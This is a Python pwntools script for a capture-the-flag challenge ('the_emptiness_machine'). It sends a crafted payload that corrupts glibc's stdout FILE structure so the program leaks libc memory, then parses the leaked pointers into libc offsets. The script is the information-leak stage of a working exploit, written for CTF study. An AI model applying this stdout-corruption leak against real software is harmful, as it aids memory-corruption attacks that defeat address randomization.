from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

p = process([loader, '--library-path', libc_dir, elf.path], level='error')
print("PID:", p.pid)

# Read /proc/PID/maps to get exact real libc base
maps = open(f"/proc/{p.pid}/maps").read()
libc_real_base = None
for line in maps.splitlines():
    if "libc.so" in line and "r--p" in line:
        libc_real_base = int(line.split("-")[0], 16)
        break

print("Real libc base:", hex(libc_real_base))

p.recvuntil(b": ")

fl = 0xfbad1800
# 33-byte payload: p32(fl) + p32(0) + p64(0)*3 + b"\x00"
# This sets write_base low byte to 0x00 and scanf null terminator sets byte 1 to 0x00.
# So write_base = stdout + 0x40 (offset 0x204600 in libc).
payload = p32(fl) + p32(0) + p64(0)*3 + b"\x00"
p.sendline(payload)

data = p.recvrepeat(1.5)
p.close()

print("Total data len:", len(data))

# The leak starts at offset 175 (after the prompt bytes)
leak = data[175:]
print("Raw leak hex:")
print(hexdump(leak))

# At offset 0 of leak (which is stdout + 0x40 = 0x204600 in libc):
# Offset 0x00 of leak: _IO_buf_end (0x8)
# Offset 0x08 of leak: _IO_save_base (0x8)
# Offset 0x10 of leak: _IO_backup_base (0x8)
# Offset 0x18 of leak: _IO_save_end (0x8)
# Offset 0x20 of leak: _markers (0x8)
# Offset 0x28 of leak: _chain (0x8) -> points to _IO_2_1_stdin_ (offset 0x204400 or _IO_wide_data_1 at 0x2038e0)

# Let's unpack 8-byte pointers from leak
for i in range(0, len(leak) - 7, 8):
    val = u64(leak[i:i+8])
    if val != 0:
        offset_from_libc = val - libc_real_base
        print(f"Leak offset +{hex(i)}: {hex(val)} (libc + {hex(offset_from_libc)})")
